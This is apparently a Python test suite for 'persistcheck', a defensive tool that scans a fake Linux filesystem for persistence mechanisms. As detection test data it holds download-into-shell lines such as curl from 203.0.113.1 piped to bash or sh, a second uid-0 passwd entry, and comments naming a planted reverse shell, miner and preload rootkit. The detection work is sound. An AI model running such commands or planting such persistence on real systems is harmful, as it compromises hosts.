"""
Tests for persistcheck.

Every test builds a fake filesystem in a temp folder (either the full demo
from make_demo_root.py, or a tiny one with a single file) and audits that, so
nothing ever reads or touches the machine running the tests.

Run with:
    python tests/test_checks.py
"""

import io
import os
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from make_demo_root import build
from persistcheck.checks import run_audit
from persistcheck.patterns import Severity, match
from persistcheck.reporter import print_findings


def _demo_audit(**kw):
    tmp = tempfile.TemporaryDirectory()
    root = build(Path(tmp.name))
    audit = run_audit(str(root), **kw)
    audit._tmp = tmp   # keep the folder alive as long as the audit
    return audit


def _one_file(rel, content, **kw):
    tmp = tempfile.TemporaryDirectory()
    p = Path(tmp.name) / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content)
    audit = run_audit(tmp.name, **kw)
    audit._tmp = tmp
    return audit


def _paths(audit, min_sev=Severity.LOW):
    return {f.path for f in audit.findings if f.severity.value >= min_sev.value}


# ---------- patterns on their own ----------

def test_normal_commands_match_nothing():
    assert match("17 * * * * root cd / && run-parts --report /etc/cron.hourly") == []
    assert match("ExecStart=/usr/sbin/nginx -g 'daemon off;'") == []
    assert match("alias ll='ls -la'") == []


def test_download_into_shell_is_high():
    hits = match("curl -s http://203.0.113.1/x.sh | bash")
    assert hits and hits[0].severity == Severity.HIGH


def test_temp_folder_is_high():
    assert match("ExecStart=/dev/shm/.x")[0].severity == Severity.HIGH


# ---------- the demo filesystem ----------

def test_demo_finds_every_planted_item():
    audit = _demo_audit()
    found = _paths(audit)
    expected = {
        "/etc/crontab",                                   # curl | bash
        "/var/spool/cron/crontabs/tojii",                 # reverse shell at reboot
        "/etc/systemd/system/dbus-helper.service",        # miner from /tmp
        "/home/tojii/.config/systemd/user/sync.service",  # base64 decode and run
        "/root/.bashrc",                                  # history off, sudo alias
        "/etc/rc.local",                                  # runs from /dev/shm
        "/etc/ld.so.preload",                             # preload rootkit
        "/etc/passwd",                                    # second uid 0
        "/root/.ssh/authorized_keys",                     # forced command
        "/home/tojii/.ssh/authorized_keys2",              # legacy keys file
        "/etc/sudoers.d/90-tmp",                          # NOPASSWD ALL
    }
    missing = expected - found
    assert not missing, f"missed: {missing}"


def test_demo_clean_files_are_not_flagged():
    found = _paths(_demo_audit())
    for clean in ("/etc/cron.daily/logrotate", "/etc/systemd/system/nginx.service",
                  "/etc/profile", "/home/tojii/.bashrc", "/home/tojii/.ssh/authorized_keys"):
        assert clean not in found, clean


def test_all_flag_lists_clean_entries_as_info():
    audit = _demo_audit(show_all=True)
    info = {f.path for f in audit.findings if f.severity == Severity.INFO}
    assert "/etc/systemd/system/nginx.service" in info
    assert "/home/tojii/.ssh/authorized_keys" in info


def test_only_runs_the_chosen_checks():
    audit = _demo_audit(only=["ld.so.preload"])
    assert {f.check for f in audit.findings} == {"ld.so.preload"}


def test_findings_sorted_worst_first():
    sevs = [f.severity.value for f in _demo_audit().findings]
    assert sevs == sorted(sevs, reverse=True)


# ---------- small focused cases ----------

def test_second_uid0_account_flagged_but_root_is_not():
    audit = _one_file("etc/passwd", "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n")
    users = [f.evidence for f in audit.findings]
    assert users == ["toor uid=0"]


def test_empty_preload_file_is_fine():
    audit = _one_file("etc/ld.so.preload", "\n# nothing here\n")
    assert audit.findings == []


def test_comments_are_ignored():
    audit = _one_file("etc/crontab", "# curl http://203.0.113.1/x | sh\n")
    assert audit.findings == []


def test_full_public_key_never_printed():
    key = "AAAAC3NzaC1lZDI1NTE5AAAAISomeVeryLongKeyBodyThatShouldNotBePrinted99"
    audit = _one_file("root/.ssh/authorized_keys", f"ssh-ed25519 {key} me@box\n")
    assert audit.findings
    assert key not in audit.findings[0].evidence
    assert key[-8:] in audit.findings[0].evidence


def test_symlink_out_of_root_is_not_followed():
    # A copied disk might hold a link pointing at the analyst's own files.
    with tempfile.TemporaryDirectory() as outside, tempfile.TemporaryDirectory() as root:
        secret = Path(outside) / "secret"
        secret.write_text("*/1 * * * * root curl http://203.0.113.1/x | sh\n")
        cron_d = Path(root) / "etc" / "cron.d"
        cron_d.mkdir(parents=True)
        try:
            os.symlink(secret, cron_d / "evil")
        except (OSError, NotImplementedError):
            return   # no symlink rights (some Windows setups), nothing to test
        audit = run_audit(root)
        assert audit.findings == []


def test_escape_codes_in_files_are_not_printed():
    audit = _one_file("etc/rc.local", "/tmp/x \x1b[2J\n")
    buf = io.StringIO()
    real = sys.stdout
    sys.stdout = buf
    try:
        print_findings(audit)
    finally:
        sys.stdout = real
    assert "\x1b[2J" not in buf.getvalue()


if __name__ == "__main__":
    tests = [v for k, v in list(globals().items()) if k.startswith("test_") and callable(v)]
    for t in tests:
        t()
    print(f"All {len(tests)} tests passed.")
